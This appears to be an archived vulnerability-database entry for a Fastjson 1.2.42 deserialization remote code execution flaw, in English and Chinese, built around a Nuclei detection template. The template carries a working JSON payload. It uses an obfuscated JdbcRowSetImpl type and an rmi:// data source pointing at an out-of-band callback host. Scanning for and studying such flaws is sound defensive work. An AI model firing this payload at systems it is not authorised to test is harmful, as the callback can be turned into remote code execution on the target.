---
title: 'fastjson-1-2-42-rce: Fastjson 1.2.42 - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: alibaba
product: Fastjson
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/fastjson/fastjson-1-2-42-rce.yaml
biupoc_url: https://poc.biu.life/ti/fhL61VjwRrYWopuPWG40oSMKb4SYAwgMWfhThtDZUt6r-sxujmLD-qRnEJyD_eBNFW-BjwZx4YAwbg9vnfGUUp3l7pWXedy3UwpHoZJotw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/fastjson/fastjson-1-2-42-rce.yaml
- https://s4e.io/tools/fastjson-1-2-42-rce-vulnerability-detection-scanner
- https://gist.github.com/pikpikcu/6ea7504e0518fd419cca955d8c63cff1
- https://medium.com/@knownsec404team/fastjson-deserialization-vulnerability-history-5206714ceed1
- https://www.cnblogs.com/0x28/p/14378708.html
- https://github.com/ping-0day/templates/blob/main/fastjson-1-2-42-rce.yaml
- https://whoopsunix.com/docs/components/fastjson/recurring/
---

# fastjson-1-2-42-rce: Fastjson 1.2.42 - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/fhL61VjwRrYWopuPWG40oSMKb4SYAwgMWfhThtDZUt6r-sxujmLD-qRnEJyD_eBNFW-BjwZx4YAwbg9vnfGUUp3l7pWXedy3UwpHoZJotw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Fastjson
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fastjson 1.2.42 is susceptible to a deserialization remote code execution vulnerability

## PoC

```yaml
id: fastjson-1-2-42-rce

info:
  name: Fastjson 1.2.42 - Remote Code Execution
  author: zh
  severity: critical
  description: Fastjson 1.2.42 is susceptible to a deserialization remote code execution vulnerability
  reference:
    - https://github.com/tdtc7/qps/tree/4042cf76a969ccded5b30f0669f67c9e58d1cfd2/Fastjson
    - https://github.com/wyzxxz/fastjson_rce_tool
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H
    cvss-score: 10
    cwe-id: CWE-77,CWE-502
  metadata:
    max-request: 1
  tags: fastjson,rce,deserialization,oast,vuln

http:
  - raw:
      - |
        POST / HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {
           "@type":"LL\u0063\u006f\u006d.sun.rowset.JdbcRowSetImpl;;",
           "dataSourceName":"rmi://{{interactsh-url}}/Exploit",
           "autoCommit":true
        }

    matchers-condition: and
    matchers:
      - type: word
        part: interactsh_protocol # Confirms DNS Interaction
        words:
          - "dns"

      - type: status
        negative: true
        status:
          - 200
# digest: 4a0a00473045022100892d519468353d2270c91145c40396ecb201ca9159f6f774f02220aca83590770220620dc686260c46623ffb759b02eb4fd53d65c3493fdffb26acfe25ff619af5db:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_fastjson-1-2-42-rce-fastjson-1-2-42-remote-code-execution.yaml`](../../pocs/2025/2025_fastjson-1-2-42-rce-fastjson-1-2-42-remote-code-execution.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/fastjson/fastjson-1-2-42-rce.yaml
- https://s4e.io/tools/fastjson-1-2-42-rce-vulnerability-detection-scanner
- https://gist.github.com/pikpikcu/6ea7504e0518fd419cca955d8c63cff1
- https://medium.com/@knownsec404team/fastjson-deserialization-vulnerability-history-5206714ceed1
- https://www.cnblogs.com/0x28/p/14378708.html
- https://github.com/ping-0day/templates/blob/main/fastjson-1-2-42-rce.yaml
- https://whoopsunix.com/docs/components/fastjson/recurring/
